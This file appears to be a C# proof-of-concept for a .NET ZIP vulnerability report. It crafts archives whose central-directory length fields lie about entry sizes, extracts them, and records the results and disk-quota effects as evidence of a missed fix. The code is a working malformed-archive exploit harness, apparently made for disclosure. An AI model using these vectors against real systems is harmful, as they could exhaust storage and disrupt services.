using System.Diagnostics;
using System.IO.Compression;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;

if (args.Length < 1)
{
    Console.Error.WriteLine("Usage: ZipMissedFixProbe <evidence-directory> [quota-directory]");
    return 2;
}

string evidenceDirectory = Path.GetFullPath(args[0]);
string? quotaDirectory = args.Length > 1 ? Path.GetFullPath(args[1]) : null;
Directory.CreateDirectory(evidenceDirectory);

string vectorsDirectory = Path.Combine(evidenceDirectory, "vectors");
Directory.CreateDirectory(vectorsDirectory);
string controlZip = Path.Combine(vectorsDirectory, "control.zip");
string candidateZip = Path.Combine(vectorsDirectory, "candidate-firstfix.zip");
VectorReceipt controlReceipt = CreateVector(controlZip, [29, 29, 29]);
VectorReceipt candidateReceipt = CreateVector(candidateZip, [66_060_288, 29, 29]);

var result = new Dictionary<string, object?>
{
    ["schema"] = "msrc.dotnet.cve-2026-133285.patched-release-missed-fix.v1",
    ["capturedUtc"] = DateTimeOffset.UtcNow.ToString("O"),
    ["runtime"] = RuntimeInformation.FrameworkDescription,
    ["os"] = RuntimeInformation.OSDescription,
    ["architecture"] = RuntimeInformation.ProcessArchitecture.ToString(),
    ["sdkGate"] = Environment.GetEnvironmentVariable("PROBE_SDK"),
    ["controlVector"] = controlReceipt,
    ["candidateVector"] = candidateReceipt,
    ["compressionAssembly"] = AssemblyReceipt(typeof(ZipArchive).Assembly),
    ["zipFileAssembly"] = AssemblyReceipt(typeof(ZipFile).Assembly),
    ["controlRead"] = ReadAll(controlZip),
    ["candidateRead"] = ReadAll(candidateZip),
    ["controlExtract"] = Extract(controlZip, Path.Combine(evidenceDirectory, "control-extract")),
    ["candidateExtract"] = Extract(candidateZip, Path.Combine(evidenceDirectory, "candidate-extract")),
};

if (quotaDirectory is not null)
{
    result["quota"] = RunQuotaScenario(candidateZip, quotaDirectory);
}

string json = JsonSerializer.Serialize(result, new JsonSerializerOptions { WriteIndented = true });
File.WriteAllText(Path.Combine(evidenceDirectory, "result.json"), json + Environment.NewLine);
Console.WriteLine(json);
return 0;

static object AssemblyReceipt(Assembly assembly)
{
    string path = assembly.Location;
    FileVersionInfo info = FileVersionInfo.GetVersionInfo(path);
    string? informational = assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion;
    return new
    {
        path,
        bytes = new FileInfo(path).Length,
        sha256 = Sha256File(path),
        assemblyName = assembly.GetName().Name,
        assemblyVersion = assembly.GetName().Version?.ToString(),
        fileVersion = info.FileVersion,
        productVersion = info.ProductVersion,
        informationalVersion = informational,
    };
}

static object ReadAll(string zipPath)
{
    long copied = 0;
    try
    {
        using ZipArchive archive = ZipFile.OpenRead(zipPath);
        var entries = archive.Entries.Select(e => new { e.FullName, e.Length, e.CompressedLength }).ToArray();
        foreach (ZipArchiveEntry entry in archive.Entries)
        {
            using Stream source = entry.Open();
            copied += CopyAndCount(source, Stream.Null);
        }
        return new { ok = true, copied, entries };
    }
    catch (Exception exception)
    {
        return new
        {
            ok = false,
            copied,
            exceptionType = exception.GetType().FullName,
            exceptionMessage = exception.Message,
        };
    }
}

static object Extract(string zipPath, string destination)
{
    ResetDirectory(destination);
    try
    {
        ZipFile.ExtractToDirectory(zipPath, destination, overwriteFiles: true);
        return new
        {
            ok = true,
            outputs = OutputReceipt(destination),
            allocatedBytes = TryGetAllocatedBytes(destination),
        };
    }
    catch (Exception exception)
    {
        return new
        {
            ok = false,
            exceptionType = exception.GetType().FullName,
            exceptionMessage = exception.Message,
            outputs = OutputReceipt(destination),
            allocatedBytes = TryGetAllocatedBytes(destination),
        };
    }
}

static object RunQuotaScenario(string candidateZip, string quotaDirectory)
{
    ResetDirectory(quotaDirectory);
    string extractionDirectory = Path.Combine(quotaDirectory, "extract");
    Directory.CreateDirectory(extractionDirectory);

    bool extractOk;
    string? extractException = null;
    try
    {
        ZipFile.ExtractToDirectory(candidateZip, extractionDirectory, overwriteFiles: true);
        extractOk = true;
    }
    catch (Exception exception)
    {
        extractOk = false;
        extractException = exception.GetType().FullName + ": " + exception.Message;
    }

    long allocatedAfterExtract = TryGetAllocatedBytes(quotaDirectory) ?? -1;
    string protectedPath = Path.Combine(quotaDirectory, "protected-operation.bin");
    bool protectedWriteOk;
    string? protectedWriteException = null;
    try
    {
        byte[] block = new byte[1024 * 1024];
        RandomNumberGenerator.Fill(block.AsSpan(0, 64));
        using FileStream stream = new(protectedPath, FileMode.Create, FileAccess.Write, FileShare.None);
        stream.Write(block);
        stream.Write(block);
        stream.Flush(flushToDisk: true);
        protectedWriteOk = true;
    }
    catch (Exception exception)
    {
        protectedWriteOk = false;
        protectedWriteException = exception.GetType().FullName + ": " + exception.Message;
    }

    return new
    {
        extractOk,
        extractException,
        extractionOutputs = OutputReceipt(extractionDirectory),
        allocatedAfterExtract,
        protectedWriteOk,
        protectedWriteException,
        allocatedAfterProtectedWrite = TryGetAllocatedBytes(quotaDirectory),
    };
}

static long CopyAndCount(Stream source, Stream destination)
{
    byte[] buffer = new byte[81920];
    long total = 0;
    while (true)
    {
        int read = source.Read(buffer, 0, buffer.Length);
        if (read == 0)
        {
            break;
        }
        destination.Write(buffer, 0, read);
        total += read;
    }
    return total;
}

static object[] OutputReceipt(string directory)
{
    if (!Directory.Exists(directory))
    {
        return [];
    }

    return Directory.EnumerateFiles(directory, "*", SearchOption.AllDirectories)
        .OrderBy(path => path, StringComparer.Ordinal)
        .Select(path => (object)new
        {
            relativePath = Path.GetRelativePath(directory, path),
            logicalBytes = new FileInfo(path).Length,
            sha256 = Sha256File(path),
        })
        .ToArray();
}

static long? TryGetAllocatedBytes(string path)
{
    if (!OperatingSystem.IsLinux() && !OperatingSystem.IsMacOS())
    {
        return null;
    }

    try
    {
        ProcessStartInfo startInfo = new("du")
        {
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false,
        };
        startInfo.ArgumentList.Add("-sk");
        startInfo.ArgumentList.Add(path);
        using Process process = Process.Start(startInfo)!;
        string output = process.StandardOutput.ReadToEnd();
        process.WaitForExit();
        string first = output.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries)[0];
        return checked(long.Parse(first) * 1024L);
    }
    catch
    {
        return null;
    }
}

static void ResetDirectory(string path)
{
    if (Directory.Exists(path))
    {
        Directory.Delete(path, recursive: true);
    }
    Directory.CreateDirectory(path);
}

static string Sha256File(string path)
    => Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(path))).ToLowerInvariant();

static VectorReceipt CreateVector(string path, long[] declaredLengths)
{
    string[] names = ["entry-0.bin", "entry-1.bin", "entry-2.bin"];
    byte[][] payloads = Enumerable.Range(0, 3)
        .Select(index => Encoding.ASCII.GetBytes(("proof-" + index + "-" + new string('X', 21))[..29]))
        .ToArray();

    using MemoryStream localBlob = new();
    using MemoryStream centralBlob = new();
    var entries = new List<object>();
    long offset = 0;

    for (int i = 0; i < names.Length; i++)
    {
        byte[] name = Encoding.ASCII.GetBytes(names[i]);
        byte[] payload = payloads[i];
        uint crc = Crc32(payload);

        using (BinaryWriter writer = new(localBlob, Encoding.UTF8, leaveOpen: true))
        {
            writer.Write(0x04034B50u);
            writer.Write((ushort)20);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write(crc);
            writer.Write((uint)payload.Length);
            writer.Write((uint)payload.Length);
            writer.Write((ushort)name.Length);
            writer.Write((ushort)0);
            writer.Write(name);
            writer.Write(payload);
        }

        using (BinaryWriter writer = new(centralBlob, Encoding.UTF8, leaveOpen: true))
        {
            writer.Write(0x02014B50u);
            writer.Write((ushort)20);
            writer.Write((ushort)20);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write(crc);
            writer.Write((uint)payload.Length);
            writer.Write((uint)declaredLengths[i]);
            writer.Write((ushort)name.Length);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((ushort)0);
            writer.Write((uint)0);
            writer.Write((uint)offset);
            writer.Write(name);
        }

        entries.Add(new
        {
            name = names[i],
            localOffset = offset,
            actual = payload.Length,
            centralLength = declaredLengths[i],
            centralCompressedLength = payload.Length,
            crc32 = crc.ToString("x8"),
        });
        offset = localBlob.Length;
    }

    using MemoryStream archive = new();
    localBlob.Position = 0;
    localBlob.CopyTo(archive);
    centralBlob.Position = 0;
    centralBlob.CopyTo(archive);
    using (BinaryWriter writer = new(archive, Encoding.UTF8, leaveOpen: true))
    {
        byte[] comment = Encoding.ASCII.GetBytes("0123456789ab");
        writer.Write(0x06054B50u);
        writer.Write((ushort)0);
        writer.Write((ushort)0);
        writer.Write((ushort)3);
        writer.Write((ushort)3);
        writer.Write((uint)centralBlob.Length);
        writer.Write((uint)localBlob.Length);
        writer.Write((ushort)comment.Length);
        writer.Write(comment);
    }

    byte[] bytes = archive.ToArray();
    File.WriteAllBytes(path, bytes);
    return new VectorReceipt(
        Path.GetFileName(path),
        bytes.LongLength,
        Convert.ToHexString(SHA256.HashData(bytes)).ToLowerInvariant(),
        payloads.Sum(payload => payload.Length),
        declaredLengths.Sum(),
        entries.ToArray());
}

static uint Crc32(ReadOnlySpan<byte> data)
{
    uint crc = 0xFFFFFFFFu;
    foreach (byte value in data)
    {
        crc ^= value;
        for (int bit = 0; bit < 8; bit++)
        {
            uint mask = (uint)-(int)(crc & 1u);
            crc = (crc >> 1) ^ (0xEDB88320u & mask);
        }
    }
    return ~crc;
}

internal sealed record VectorReceipt(
    string Name,
    long Bytes,
    string Sha256,
    long ActualTotal,
    long DeclaredTotal,
    object[] Entries);
